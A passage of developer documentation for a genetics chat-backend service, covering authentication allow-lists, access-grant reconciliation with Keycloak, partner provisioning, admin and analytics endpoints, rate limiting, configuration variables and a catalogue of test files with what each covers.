Note that neither the shared `MCP_API_KEY` path nor this per-user path logs anything on success, so **mcp-server logs cannot attribute usage to a user for either** — only the Google-JWT and Keycloak branches emit an `authenticated … user: <email>` line. `user_api_tokens.last_used_at` is the only per-user record of API-token usage — and only when it can be written: the update is swallowed on failure (see above), so under a locked or full database the request is still authenticated and the sole trace is the `could not record use of API token id=…` WARNING, which names the token id but not the user.

In deployment, `ALLOWED_EMAILS` and `ALLOWED_EMAIL_DOMAINS` are sourced from the shared `bearer-auth-allowed` Kubernetes ConfigMap (defined in `genetics-results-suite/k8s/configs/`), which is also consumed by results-api so both services share an identical allow-list, and interpret it identically. That includes the `*` divergence: results-api's `app/core/auth.py:_email_allowed` took the same `allow_wildcard` keyword with the same parity-preserving default, and passes `allow_wildcard=False` at its own unmarked Google id_token path (`genetics-results-suite-g8i`). `*` is refused on every unproxied bearer path in the suite and honoured on every marker-gated proxied one, in both services.

### Admin page

| Variable | Description | Default |
|----------|-------------|---------|
| `ENABLE_ADMIN_PAGE` | Enable admin page and API endpoints | `false` |
| `ADMIN_USERS` | Comma-separated admin email addresses | `""` |

### Runtime access grants

| Variable | Description | Default |
|----------|-------------|---------|
| `ACCESS_GRANT_BUTTON_LABEL` | Caption of the admin's grant button in the chat header, and the feature switch: empty shows no button, runs no reconciler and never writes the `access_grants` table (it is still consulted) | `""` |
| `ACCESS_GRANT_EXPIRES_AT` | Deadline every grant made while it is set receives, ISO 8601 **with an offset**; a naive or malformed value makes `POST /admin/access-grants` 500 and the button advertise `expires_at: null` | `""` |
| `ACCESS_GRANT_CONFIGMAP` | oauth2-proxy's authenticated-emails ConfigMap the reconciler rewrites through the API server with the pod's projected token; empty, or no token mounted, skips that target | `""` |
| `KEYCLOAK_ADMIN_URL` | In-cluster base URL of Keycloak for the admin REST API | `""` |
| `KEYCLOAK_REALM` | Realm whose `allowedEmails` attribute and users the reconciler manages | `genetics` |
| `KEYCLOAK_ACCESS_GRANTS_CLIENT_ID` / `_SECRET` | Confidential client with `realm-management` roles (`manage-realm`, `manage-users`, `view-users`) the reconciler authenticates as; the secret is the switch for the Keycloak target | `access-grants` / `""` |
| `SMTP_HOST`, `SMTP_PORT`, `SMTP_USERNAME`, `SMTP_PASSWORD` | Authenticated SMTP with STARTTLS for the notification; no host means grants are made but nobody is mailed, and the response says so | `""`, `587` |
| `ACCESS_GRANT_EMAIL_FROM`, `_REPLY_TO`, `_SUBJECT`, `_BODY_FILE` | The notification's headers and the file holding its plain-text body, in which `{email}` is replaced with the granted address | `""` |

`access_grants.py` owns the feature; `routers/access_grants.py` exposes it. The `access_grants`
table in `llm_config.db` (one row per address: who granted it, the deadline, revocation, e-mail
outcome, and a deactivation mark) is the **record**; the oauth2-proxy file and the Keycloak realm
attribute are **derived** from it by `AccessGrantReconciler` — on every grant and revocation, every
30 s, and at startup — as the static `ALLOWED_EMAILS` plus the active rows, so a deploy that
re-renders either copy from terraform is repaired within one pass and expiry needs no scheduled
job. The reconciler also disables the Keycloak account of a grant that has ended and re-enables it
on a re-grant, since the realm's first-broker-login gate only runs once per person; an ended row is
marked `deactivated_at` once that has happened (or at once, when there is no Keycloak target), so
it is not queried again. The two targets fail independently and are retried next pass.

The endpoints, all under `admin_required` and 404 when the label is unset: `GET /chat/v1/admin/access-grants`
lists every row with `active`; `POST` with `{email, confirm_unknown_provider?}` normalises the
address, classifies it (`classify_provider`: `google`/`apple`/`microsoft` for the consumer
domains, otherwise a DNS-over-HTTPS MX lookup — Google-hosted → `google-workspace`, iCloud+ →
`apple`, Outlook's regional consumer domains → `microsoft`, Microsoft 365 → `microsoft-365`,
anything else or a failed lookup → `unknown`) and, for `unknown` without the confirmation flag,
answers `granted: false` so the UI can warn that only a Google, Apple or Microsoft identity can
sign in; otherwise it
upserts the row, kicks the reconciler and mails the person, reporting `email_sent`/`email_error`
without undoing the grant when the mail fails. A re-POST of an active address is idempotent and
does not mail again. `DELETE /chat/v1/admin/access-grants/{email}` revokes; `POST …/{email}/email`
resends. `GET /chat/v1/access-grants/check?email=` is internal (the marker, and no identity
header, as `/tokens/validate`) and is how results-api and mcp-server — which have no copy of the
table — honour grants after their own static list misses, each caching the answer for 60 s
(`access_check.py` here, `app/core/auth.py:_has_access_grant` there). Within chat-backend,
`auth.core._email_allowed` consults the table directly after a static miss, which is also what
makes `/tokens/validate` refuse a per-user API token whose owner has lost access: **a key is only
as valid as its owner's allow-list standing**, so a granted user's keys stop the moment the grant
does and work again on a re-grant, with no revocation step. `/chat/v1/auth` advertises
`access_grants: {label, expires_at}` to admins when the label is set and `null` to everyone else.

### Year-in-review ("GeneGenie Wrapped")

`GET /chat/v1/chat/wrapped` (`routers/wrapped.py`) returns the caller's most recent
year-in-review from the `user_wrapped` table in `chat_history.db`, or `null`; the chat front
page shows a section only when it gets one back. The content is written by hand, not
generated by the service, and the stored row is also the audience: a user sees the section
exactly when a row exists for them, so neither the user list nor the content is in the repo
or the image. `scripts/wrapped.py` stores (`set`, JSON on stdin, validated against
`WrappedContent`), lists and deletes rows and is run inside the chat-backend pod.

### Partner user provisioning for the jwt-bearer grant

| Variable | Description | Default |
|----------|-------------|---------|
| `BROKER_PROVISIONING_CLIENTS` | Comma-separated Keycloak client ids allowed to call `POST /provision/{alias}`; each is also the alias of the identity provider its RFC 7523 assertions come from. Empty = the route is 404 | `""` |

`broker_provisioning.py` owns it; `routers/broker_provisioning.py` exposes it, mounted with **no
`/chat/v1` prefix** because auth-gateway routes `/provision/` here without an oauth2 session, as it
does `/mcp`. The need: Keycloak's JWT Authorization Grant resolves an assertion's `sub` only through
an existing federated-identity link on the partner's identity provider and never creates one, so a
partner (brainzzz is the first) vouching for someone who has never signed in to GeneGenie gets
`invalid_grant "User not found"`. The partner then calls `POST /provision/{alias}` with
`{"email"}` and a **client-credentials token of its own Keycloak client** as the bearer: the token
is verified against the realm JWKS (in-cluster URL when `KEYCLOAK_ADMIN_URL` is set), `iss` must be
`OAUTH_ISSUER`, `azp` must equal the alias and `preferred_username` must be
`service-account-<azp>` — a *user* token the partner obtained through the grant names a person,
not the partner, and is refused with 401. The audience is deliberately not checked: the client's
audience mapper stamps `/mcp` onto every token it issues, and who the token was issued to is what
matters here. The address is normalised (trimmed, lower-cased, one `@`) and must pass the same
`_matches_allow_list(allow_wildcard=False)` as the token paths; then, as the access-grants service
account (`KEYCLOAK_ACCESS_GRANTS_CLIENT_SECRET` is one of the switches, with the admin URL,
`OAUTH_ISSUER` and the client list), the user is created when missing (`enabled`,
`emailVerified`, username = e-mail) and linked to the provider when unlinked (`userId` and
`userName` = the e-mail, which is what the partner sends as `sub`). The response is
`{email, created, newly_linked}`; a repeat is a no-op. An account the access-grant reconciler has
**disabled stays disabled** and answers 409 — the partner's word is not a re-grant. 403 for an
address outside the allow-list, 400 for a non-address, 502 when Keycloak fails, 404 for an alias
not on the list or when any switch is unset. Trust, stated plainly: a listed client can make any
allow-listed address reachable through its own assertions; that is what "no GeneGenie login"
means, and the allow-list is the boundary that stays ours. The suite's
`docs/mcp-oauth-onboarding.md` has the partner-side contract and the staging proving ground that
drives this route.

When `ENABLE_ADMIN_PAGE=true`, admin endpoints are available at `/chat/v1/admin/`. Access control depends on `REQUIRE_AUTH`:
- `REQUIRE_AUTH=false` (dev mode): any user can access admin endpoints
- `REQUIRE_AUTH=true`: only users listed in `ADMIN_USERS` can access admin endpoints

`REQUIRE_AUTH` is read in exactly one place, `settings.require_auth`. `auth.dependencies` used to
snapshot it into a module global at import time while `chat_api.py`'s `/chat/v1/auth` re-read
`os.environ` per request; production never disagreed (nothing in `src/` writes `os.environ` at
runtime), but the two could not be moved together in a test, so the `is_admin` the frontend shows
its admin UI on could contradict the `admin_required` gate on the endpoints behind it
(`genetics-results-suite-pol`). The global is gone rather than aliased, so a test still patching
`auth.dependencies._require_auth` now fails loudly; use `conftest.settings_env(REQUIRE_AUTH=…)`,
which patches the environment and rebuilds the cached `Settings`. Routing the gate through
`Settings` does **not** change which sources are visible: `chat_api.py` calls `load_dotenv()`
before it imports the auth dependencies and is their only importer, so the old global already saw
`.env`. What it changes is that a `Settings` instance cannot exist before `config/settings.py`'s own
module-level `load_dotenv()`, so the ordering hazard is structurally impossible rather than merely
untriggered. In k8s the variable is set in the container env either way.

`INTERNAL_API_SECRET` now goes through the same field, `settings.internal_api_secret`
(`genetics-results-suite-avt`). It had four independent readers — `auth/dependencies.py` and
`routers/api_tokens.py` snapshotted it at import, `tools/executor.py` and `mcp_server.py` read it
live — so the four could disagree. It was fail-closed throughout (an empty secret skips the bearer
branch entirely and falls through to requiring the IAP header, rather than comparing against `""`),
and `tests/test_internal_api_secret.py` now pins both that and the agreement of all four consumers
by setting the environment *after* import, which is exactly what a snapshot cannot see.

**The identity header is not a credential on its own** (`genetics-results-suite-th2`). Anything
that can reach chat-backend on the pod network can set `X-Goog-Authenticated-User-Email` to any
string, so `auth/core.py:get_authenticated_user` honours it only when the request also carries the
trusted-proxy marker, and then holds the address to `ALLOWED_EMAILS`/`ALLOWED_EMAIL_DOMAINS` (which
fails open, with a warning, when a deployment configures neither). `auth/dependencies.py:auth_required`
resolves: marker + allow-listed header → that user; marker + non-allow-listed header → 401, never a
downgrade to `mcp-tool`; marker alone → `mcp-tool`; header alone → 401.

`auth/core.py:is_internal_caller` is the **single** place `INTERNAL_API_SECRET` is compared, and it
accepts the marker in either transport:

- `X-Internal-Auth: <secret>` — auth-gateway's, on the two locations proxying browser traffic here
  (`/chat/v1/` and `= /status`). A dedicated header rather than `Authorization` so that a
  chat-backend still on the previous image ignores it: with the marker on `Authorization`, the old
  code matches the bearer *before* it reads the identity header, and every browser user during the
  gateway-leads-backend rollout window would have resolved to the one `mcp-tool` identity — owning
  their sessions, messages, downloads and API tokens permanently.
- `Authorization: Bearer <secret>` — results-api's and mcp-server's, unchanged. Service-to-service
  callers with no `Authorization` of their own to displace.

The two are equivalent **here** — this answers "is the caller in-cluster", and both are.
Deliberately so: the transport carries no authority, since any holder of the secret can pick
either one. Sandbox dispatch keys on a different fact and a different key
(`genetics-results-suite-4h6.84`): `auth/core.py:is_gateway_caller` compares
`GATEWAY_IDENTITY_SECRET` from `X-Gateway-Auth` — a secret auth-gateway and chat-backend hold
and mcp-server and results-api do not — and `auth/dependencies.py:gateway_asserted_identity`
reduces "that secret **and** an identity header" to one boolean, which `POST /chat/v1/chat`
passes down to `run_analysis` (see "the dispatch requires a secret only auth-gateway holds"
above). `auth_required`'s precedence is unchanged: every route other than sandbox dispatch is
legitimately reachable by any marker holder.

Both compare as **bytes**: `hmac.compare_digest` on `str` raises `TypeError` for a non-ASCII value,
and a 500 from a forged header is a worse failure mode than a 401. **The two sides use different
codecs on purpose** (`genetics-results-suite-ctq`): the presented value is re-encoded **latin-1**,
which undoes exactly how starlette decoded the raw header bytes (verified on the pinned starlette
0.50.0) — UTF-8 re-encoded the mojibake instead (`b"s\xc3\xa9cret"` came back out as
`b"s\xc3\x83\xc2\xa9cret"`). `INTERNAL_API_SECRET` stays **UTF-8**. This is *not* justified by
"callers transmit it UTF-8-encoded": measured off a real socket, the clients disagree with each
other — node fetch/undici (the browser BFF) and python-requests put latin-1 on the wire, aiohttp
puts UTF-8, and httpx 0.28, which is this repo's own client, refuses to send a non-ASCII header
value at all (`UnicodeEncodeError` client-side). Byte-exactness across all callers is therefore
unachievable, and under a hypothetical non-ASCII secret this pairing would authenticate the
aiohttp-shaped caller and 401 the BFF-shaped one — the reverse of the old UTF-8/UTF-8 pairing.
What makes the comparison well defined is the **ASCII invariant**, now enforced rather than
assumed: `config.require_internal_api_secret` — the startup check the deployed entrypoints already
call (`genetics-results-suite-618`) — additionally refuses a non-ASCII secret, so the pod fails
readiness and the rollout stalls with the old pods still serving instead of every internal call
401ing at request time. It stays silent for an unset secret in the sense that matters: an unset
secret still gets 618's own message, and the paths that legitimately have none (a local run, the
sandbox image) never call it. Every codec coincides on ASCII, so nothing observable changed.
There is no `try/except UnicodeEncodeError` around the re-encodes as there is in results-api,
because this `is_internal_caller` takes a starlette `Request` and can only see a str starlette
itself latin-1-decoded; the comment there says so. `tests/test_auth_header_trust.py` pins the
ASCII case, the UTF-8-wire case, and — with a hand-built ASGI scope — which raw wire bytes
authenticate under a non-ASCII secret, which TestClient cannot express because
`starlette/testclient.py` re-encodes httpx's decoded header str as UTF-8.
`tests/test_internal_api_secret.py` pins the startup guard. `POST /chat/v1/tokens/validate`
is the only route with no auth dependency; it calls the same helper (it used to repeat the
comparison, on `str`, and drifted) and additionally rejects any request carrying an identity header,
since its genuine callers never assert one.

Admin endpoints:
- `GET /chat/v1/admin/sessions` — list all sessions with filters and pagination. Each session item carries conversation-analysis fields (LEFT JOINed from `conversation_analysis`): `disposition`, `issue_count`, `issue_categories` (list of strings), `llm_rating` (the `llm_quality_score`, 1-5 or null), `success_label`; and `usd`, the conversation's recorded list-price cost summed from `chat_turn_metrics` rows carrying its id (`ChatHistoryDB.get_session_costs`, one query for the whole table), `null` when no turn is attributed to it — which a turn recovered from a log line without a session id cannot be. Message counts and the latest instruction set come from covering indexes (`get_message_counts`, `get_latest_instruction_set_ids`), never from the messages themselves: the page requests every session at once, and loading their messages reads the whole database on the event loop, stalling open chats. Filters: `user`, `date_from`, `date_to`, `session_id`, plus analysis filters `disposition` (exact), `success_label` (exact), `min_issues` (keep sessions with `issue_count >= N`), and `rating`. The `rating` param is a **string**: `"1"`..`"5"` filter the exact LLM rating, and the sentinel `"NA"` filters to unrated sessions (no `llm_quality_score`, i.e. unanalyzed sessions or rows with a NULL score). NA is implemented via the `unrated: bool` param on `ChatHistoryDB.list_all_sessions` (`a.llm_quality_score IS NULL`). The paginated `total` reflects all active filters.
- `GET /chat/v1/admin/sessions/{id}` — session detail with all messages
- `GET /chat/v1/admin/analytics/usage?period=week|month|year` — daily usage stats (unique users, conversations) as `data`, plus `lead_in`: the days just before the window, so the page's trailing 7-day average is right from the window's first day. `lead_in` is zero-filled, and empty when nothing was recorded before the window (`ChatHistoryDB._split_lead_in`); the cost endpoint carries the same field
- `GET /chat/v1/admin/analytics/cost?period=week|month|year` — the Cost and usage tab: `daily` (`date`, `usd` summed from `chat_turn_metrics`) and `users` (`user`, `conversations`, `avg_messages`, `max_messages`, `usd`, `avg_usd`, `max_usd`), both over the same `created_at >= date('now', -N days)` window the usage endpoint uses. `conversations` and the message figures (all roles, unrounded — the tab rounds) describe the sessions *created* in the window; `usd` sums every turn *recorded* in it, so a user can show spend with no conversations or the reverse, and rows whose `user_id` is NULL group under `(unknown)`. `avg_usd` / `max_usd` are over a conversation's whole attributed cost (every turn carrying its `session_id`, whenever it ran), averaged across the window's sessions that have at least one such turn, and `null` when none does — a session whose turns were recovered from log lines without a session id would otherwise read as free. Sorted by spend, then name. Sourced from `ChatHistoryDB.get_cost_analytics`.
- `GET /chat/v1/admin/analytics/quality` — raw per-conversation analysis rows for the Quality plots tab (`rows` of `session_id`, `created_at`, `llm_quality_score`, `llm_disposition`, `success_label`, `issue_categories`). Returned unaggregated (ordered by `created_at`); the frontend does the rolling-window aggregation client-side. Sourced from `ChatHistoryDB.list_all_analysis_rows`.
- `GET /chat/v1/admin/feedback` — unified, paginated feed of all user feedback sorted by `created_at` DESC. Merges two sources: standalone feedback from the `user_comments` table (submitted via the Feedback dialog) and per-session comments from `chat_sessions.comment`. Response includes `items` (each with `user`, `comment`, `preview`, `created_at`, `source`, and optional `session_id`), `total` count, `latest_at` timestamp, and pagination parameters (`offset`, `limit`). The merge is ordered by `(created_at, source, id)`, not `created_at` alone: `created_at` is `CURRENT_TIMESTAMP` in both tables and has one-second resolution, so submissions inside one second tie and neither query orders them, and a page is a slice of that order — a boundary inside a tie would show an admin one item twice and hide another. The two sources have separate id spaces (an autoincrement int, a session uuid), which never meet because `source` is compared first

The `/chat/v1/auth` endpoint includes an `is_admin` boolean in its response, used by the frontend to show/hide the admin menu.

### Rate limiting

| Variable | Description | Default |
|----------|-------------|---------|
| `RATE_LIMIT_PER_HOUR` | Max chat messages per user per hour | `40` |
| `RATE_LIMIT_PER_DAY` | Max chat messages per user per day | `100` |
| `RATE_LIMIT_PER_WEEK` | Max chat messages per user per week | `300` |

The windows are rolling and survive a restart: every admitted request is written to
`rate_limit_requests` in `chat_history.db` as a user and a time only, and read back at
startup. A secret chat's request is counted there as well, which is why the row carries no
session or message id.

Rate limiting is per user email (from `X-Goog-Authenticated-User-Email` header) and applies to `POST /chat/v1/chat`. All three limits use sliding windows over one in-memory timestamp list per user, restored from `rate_limit_requests` at startup as described above. Returns HTTP 429 naming the limit hit and how long until it lifts (also as `Retry-After`); when several limits are hit it quotes the longest wait. The refusal is recorded as a zero-cost `chat_turn_metrics` row, `outcome='rate_limited'`.

### MCP server options

| Variable | Description |
|----------|-------------|
| `LOG_LEVEL` | Logging level: `DEBUG`, `INFO`, `WARNING`, `ERROR` (default `INFO`) |
| `MCP_DISABLE_TRANSPORT_SECURITY` | Allow all hosts/origins (dev only) |
| `EXTERNAL_MCP_SERVERS` | Comma-separated entries of always-on external MCP servers (gnomAD, Open Targets, C3PO); entry syntax under "External MCP proxying" |
| `EXTERNAL_MCP_EXCLUDE_TOOLS` | Tool names to exclude from proxying |
| `EXTERNAL_MCP_STATE_DIR` | Directory where a rotated OAuth refresh token is persisted for `oauth=` entries; unset, a rotation dies with the process |
| `ENABLE_CREDIBLE_SETS_STATS` | Enable `get_credible_sets_stats` tool (default `false`) |
| `ENABLE_LITERATURE_SEARCH` | Enable `search_scientific_literature` (default **`true`** — the only flag here that is on by default, so it removes a shipped tool rather than adding an optional one). Set `false` to measure the genetics tools without an external literature API's key, latency or spend in the comparison |
| `SANDBOX_ENABLED` | Whether a sandbox supervisor is actually serving `SANDBOX_URL`. Enables `run_analysis` (default `false`) |
| `RAG_MCP_SERVER` | URL of the always-on RAG MCP server |
| `DEFAULT_TOOL_PROFILE` | Profile served as `chat_tool_profile` to users who have not chosen one (see "Profile behavior"); empty = the browser's own default, which resolves to the no-code surface (default empty) |

These flags feed `settings.disabled_tools` (as does `ENABLE_SUBAGENTS`), which the MCP server, the chat API and the subagents all read, so a disabled tool is invisible on every surface rather than only unregistered on one.

Default external servers:
- gnomAD: `https://gnomad-mcp-dpsnoyqx6q-uc.a.run.app`
- Open Targets: `https://mcp.platform.opentargets.org`
- C3PO: `https://mcp.c3po.bio|path=/|timeout=120|oauth=C3PO_MCP_OAUTH|prefix=c3po|tools=<read-only names>` — the deployed entry is in genetics-results-suite's `docs/chat-tool-reference.md` § 6
- DepMap (daly only): `https://mcp.depmap.org|timeout=120|oauth=DEPMAP_MCP_OAUTH|prefix=depmap|tools=<query and analysis names>` — same place

### Subagent options

| Variable | Description | Default |
|----------|-------------|---------|
| `ENABLE_SUBAGENTS` | Enable the `launch_subagents` tool | `false` |
| `SUBAGENT_MODEL` | Model for subagents (falls back to `fast_model`) | `""` |
| `SUBAGENT_TIMEOUT` | Seconds per subagent execution | `120` |
| `SUBAGENT_ALLOWED_PATHS` | Comma-separated directories for file access | `""` |

## Logging

The application uses structured JSON logging for GCP Cloud Logging via `logging_config.py`:

- **GCPJsonFormatter**: Outputs JSON with `timestamp`, `severity`, `logger`, `message`, and optional `exception` fields. On GKE, stdout is automatically captured by fluentbit and sent to Cloud Logging.
- **MCP Server (stdio)**: Uses standard Python logging to stderr (stdout reserved for MCP protocol)
- **MCP Server (SSE/HTTP)** and **Chat API**: Use GCP JSON logging to stdout
- **Log level**: Controlled by `LOG_LEVEL` env var (default `INFO`)
- **Noisy loggers suppressed**: `uvicorn.access`, `httpx`, `httpcore`, `urllib3`, `asyncio` are set to WARNING

**Cost logging**: Every Anthropic API call logs estimated cost based on model pricing and token usage (input, output, cache read, cache creation). A summary line is logged when the chat completes with total tokens and cost. Cost is logged even for secret chats. User email is included in all log lines. Subagent API calls also track token usage: `SubagentResult` includes `input_tokens` and `output_tokens` accumulated across all iterations, and an aggregated cost log line is emitted after `launch_subagents` completes.

Log levels:
- **INFO**: Server startup, tool registration, external server connections, API call cost
- **WARNING**: Fallback scenarios (e.g., Tavily→DuckDuckGo)
- **ERROR**: API failures, tool execution errors (with tracebacks)
- **DEBUG**: HTTP call details, SSE parsing

## Testing

Tests are in `tests/` using pytest with pytest-asyncio:

| Test file | Coverage |
|-----------|----------|
| `test_mcp_server.py` | MCP server initialization and tool registration |
| `test_chat_api.py` | FastAPI endpoints (status, tools, chat), including the reasoning opt-in: a default request does not set `capture_thinking` (the UI path is unchanged) and a request that does gets `thinking_summary` events with their iteration. Every test in the file runs against a stubbed `stream_chat` on the real service singleton, so none reaches a provider even where an API key is configured; the two client handles are stubbed with it, and the tool-introspection endpoints still get the real object |
| `test_tools.py` | Tool executor methods |
| `test_unknown_profile_warning.py` | Tool-profile drift between this server and the browser: an unrecognised `tool_profile` still coerces to the no-code surface but logs a WARNING naming the value, what it resolved to and the recognised set, once per distinct value and bounded; `KNOWN_TOOL_PROFILES` is pinned against a literal so changing the accepted set forces a decision about `genetics-results-browser/src/features/chat/chat.types.ts`, and the collapse of the legacy names onto the no-code surface is asserted rather than assumed |
| `test_executor_resilience.py` | Upstream-unreachable handling in `_ResilientAsyncClient` |
| `test_sandbox_client.py` | Sandbox transport against a stubbed HTTP layer (no sandbox, no credentials): the exact request field set, the tokens travelling in the body and never in a header, `execution_id` being the `jti` of both tokens, fail-closed on an unset signing key (nothing is sent), token redaction from logs and exception text (from `error.message` and from `error.type`, the latter asserted on `SandboxError.error_type` too), the result returned unchanged (including a failing script, which is a 200 and not an exception, and an unrecognised open-ended `error.type`), the 429 retry minting a **fresh** `execution_id`, `Retry-After` honoured and capped, `409 TokenExpired` retried immediately while `409 DuplicateExecutionId` is not retried at all, the read deadline clearing queue wait plus the full run, unreachable/`NotReady`/gateway failures separated from script failures, and the local pre-flight rejections, which cover every caller-supplied value the body carries (over-ceiling `timeout_s` rejected not clamped, empty or oversized `code`, an `execution_id` that is not §2's canonical uuid4, an empty `user` or `session_id` — all `SandboxRejected`, so a caller catching `SandboxError` cannot miss one) |
| `test_code_execution_tools.py` | The code-execution tool layer with no sandbox and no credentials: the SDK catalogue rendering (and what it does **not** disclose), `read_artifact`'s HTTP proxy and its `(sub, sid)`-scoped resolution (another **user** presenting this session id, and another session's name, both indistinguishable from a missing one — the cross-user negative for `genetics-results-suite-dh3` — the fail-closed answer when either half of the key is absent, the most-recent-wins collision tiebreak, TTL expiry, the bounded map, the 512 KiB cap and the `409`/`413` mappings), the `artifacts_retained_in_clear` signal rendered only when true, and `run_analysis` against a stubbed transport — the fail-closed path reported as a non-retryable operator error with **nothing sent**, the handler's exception clauses asserted by AST so no `except Exception` can reappear above the named one, the 300 s turn budget (checked against the transport's own constants, not a copied number) reported as "may still be running" rather than as a script failure, each transport failure class kept distinct from a broken script, `execution_id` never reaching the model, a manifest rebuilt to name/size/content_type with paths and URLs dropped, an unknown `status`, an unknown `error.type` and unknown top-level fields all tolerated, and `llm_service` stripping a model-supplied `user`/`session_id` before injecting the authenticated pair into **both** `run_analysis` and `read_artifact` |
| `test_db.py` | Database operations, LLM-config write transaction safety, LLM-config journal mode (WAL, and the reader/writer concurrency it buys), same-second tiebreak in the tool-description, user-setting and user-comment accessors (`changed_at`/`created_at` have one-second resolution, so the later `id` wins; both row orders, blank timestamps, several keys tied at once), and malformed-stamp reads (a NULL or unparseable `changed_at` degrades to the epoch in the singular and plural accessors alike rather than raising or dropping the key, and a group holding both a NULL and a sentinel stamp, `''` or `0` — the one shape that separates the `IS` join from a coalescing one — resolves to the same row in both, and the comment and tool-history reads degrade the same way), chat-history write transaction safety (every write accessor over a failed DML and a failed commit, the retained lock, and the multi-DML writes rolled back whole), and the zone the write path returns (the saves, the version history and `add_user_comment` hand back aware UTC, as the reads do) |
| `test_chat_history_router.py` | Chat history API |
| `test_llm_config_router.py` | LLM config API |
| `test_llm_config_db_migration.py` | One-shot import of legacy per-user instructions into instruction sets |
| `test_instruction_sets_db.py` | Instruction-set accessors: per-user scoping, write-time caps (including a concurrent-create race), over-cap rows reported not truncated, history, archiving, ordering, timestamp degradation, transaction safety (rollback on failure or on a failed commit, update racing an archive, update's read-modify-write under the write lock, reads never returning uncommitted rows) |
| `test_llm_service.py` | Replayed-history helpers: `tool_use`/`tool_result` pairing, marker stripping, cache breakpoint, truncation item counting; and the dispatch guard — a tool outside the set the request advertised is refused as a `tool_result` and never reaches the executor, in both directions, with the check reading the resolved set rather than any profile string |
| `test_stream_truncation.py` | The Anthropic streaming loop itself (the rest of the suite mocks `stream_chat` wholesale): `max_tokens` continuation, resuming a turn that presented unfilled results, the throttled contentless `thinking` keepalive, the reasoning opt-in — no `thinking_summary` without `capture_thinking`, the summary emitted with its iteration when asked for, `redacted_thinking` emitting nothing, and thinking staying out of `message_content` in **both** cases so opting in cannot persist or replay it — and refusals: the server-side fallback's request fields and marker handling, the category read off the `message_delta` rather than the final message, and the client-side credit retry — the continuation and from-scratch shapes, the ladder falling through 400s to a tokenless retry, a transient redemption failure leaving the refusal standing, a non-400 propagating, the retry model refusing too, the rest of the turn staying on the retry model, and the empty setting turning it off |
| `test_subagent.py` | Subagent service, skills, sandbox tools |
| `test_variant_analysis.py` | Variant list analysis tool |
| `test_downloads.py` | Download store, TSV conversion, download endpoint, and the regression guard for silent download failures: every malformed `_download_data` payload (including verbatim reproductions of the `bef` and `buc` positional-rows payloads, and a non-`str` `filename`) must raise `DownloadShapeError` out of `_convert_to_tsv`, must never return quietly from `_process_download_hints`, and must there yield `DOWNLOAD_SHAPE_NOTE` plus a `DOWNLOAD_SHAPE_DEFECT tool=…` ERROR line with a traceback *without* propagating; a `TypeError` from the store still propagates (pinning the narrow `except`); `ENOSPC`, an unwritable storage path and an unencodable upstream value each surface `DOWNLOAD_FAILED_NOTE` plus a `DOWNLOAD_FAILED tool=…` ERROR line |
| `test_bigquery_gene_tools.py` | BigQuery-backed gene tools: the two result shapes (`results` named as dicts for the model, `_download_data` positional and actually round-tripped through `_convert_to_tsv` to prove the TSV has a header row), empty results, loud failure on a `columns`/row-arity mismatch, and the injection defence on the five methods that build SQL themselves (injected gene/resource/window rejected before the query is issued, legitimate symbols quoted, `limit` honoured by both the statement and the row cap) |
| `test_sql_safety.py` | Allow-list SQL literal validation: real gene/resource ids accepted, quote/backslash/semicolon/newline/NUL payloads rejected, numeric coercion and range checks |
| `test_sdk.py` | Genetics SDK: argument-shape dispatch for every collapsed function (gene vs variant vs region vs phenotype), refusal of ambiguous or empty shapes and of arguments the selected branch cannot honour, region parsing, DataFrame return contract (positional db-api rows named from `columns`, empty results keeping their schema), `GeneticsError` on failure and on truncation, `limit` defaulting to the row ceiling, the row cap being lifted only on executors the client builds, `configure()` refusing to redirect the authenticated client, phenotype/dataset/gene-symbol lookups, the sync facade, and a subprocess check that importing the SDK pulls in no chat-backend module |
| `test_encode_regulatory_tools.py` | `get_regulatory_elements_by_variant` / `_by_gene` against a recorder of canned db-api payloads: the statements they send (a literal `chr` on every partitioned ENCODE view, no `SELECT *`, the padded predicate), input refused before any query, result shaping, and where they are offered (profile and `ENCODE_REGULATORY_ENABLED`, MCP registration, off the code surface) |
| `test_sdk_regulatory_elements.py` | `genetics.regulatory_elements_by_variant` / `_by_gene`: flat frames over the same tools, a capped list raising rather than returning a prefix, usage errors sending no query, and the profiles the SDK binds them on |
| `test_gene_group_tools.py` | Gene group membership and symbol normalization |
| `test_literature_search.py` | Literature backend selection, Perplexity metadata hydration |
| `test_myvariant.py` | myvariant.info annotation tool |
| `test_uniprot.py` | UniProt client: resolution tiers, TTL cache, variant effect |
| `test_chembl.py` | ChEMBL client: target resolution through UniProt, paging caps, phase filtering, attribution |
| `test_chembl_descriptions.py` | Every backticked name in the three ChEMBL tool descriptions and in the ChEMBL prompt blocks resolves to a parameter, a tool name, or a key of that tool's mocked happy-path result |
| `test_temperature.py` | Temperature off by default, model-specific rejection (`model_rejects_temperature()`) |
| `test_analyze_conversations.py` | Conversation analysis: parsing, categorization, metrics, eval export; `session_is_literature_bearing` (a direct call and a `launch_subagents` `literature_review` task, neither for an unrelated tool), the `literature_bearing` tag on every exported case, `--literature-bearing` restricting the pool before the per-topic sample, and the per-topic cap itself — the default still applies unadorned, `max_per_topic=0` exports the whole pool uncapped, and an explicit `--max-per-topic` overrides either default |
| `test_literature_judge.py` | Literature-evidence judge harness, no network: the `[F..]`/`[G..]` label loader (a `VOID` line skips an overturned entry) and prefix resolution of message ids, the literature-bearing-turn predicate, tool results matched to calls by id, the agreement arithmetic (finding pairs, counter-examples violated by category or by quoting the praised passage; a finding with no category counts toward neither and is reported as dropped), the prod-rows cache name following `--users` and `--context`, the deterministic half split, the category mix, and the replay-JSON loader — both the documented `question`/`answer` shape and replay_benchmark.py's own `--output` report shape (told apart by `status`, non-`"ok"` turns skipped), including that only the harness shape's turns carry an arm and `summarize_by_arm` splits a replay's judgements by it while pooling turns with none |
| `test_conversation_analysis_db.py` | Conversation analysis cache tables, upsert idempotency, staleness selection |
| `test_analysis_timeseries.py` | Rolling-window series aggregation |
| `test_memory_digest.py` | Entity extraction from stored `tool_use` inputs (real parameter names, views and column-keyed literals mined out of SQL and script text, free-text search queries excluded, tool results never read, malformed `content_json`) and the premise script over a synthetic DB carrying only the production tables — the returning/re-mention counts, the absent `chat_turn_metrics` reported rather than raised, no user id or session id in the output, and the `--bundle` output agreeing with the module it was cut from. Also `cluster_sessions` (chain linkage, the `min_shared` threshold, strict kinds only, order-independent numbering) and the M1/M2/M3 shares over a two-project synthetic history, including the pseudonym agreeing with `memory_gate.user_log_hash` |
| `test_admin_router.py` | Admin router endpoints, auth guards, DB methods |
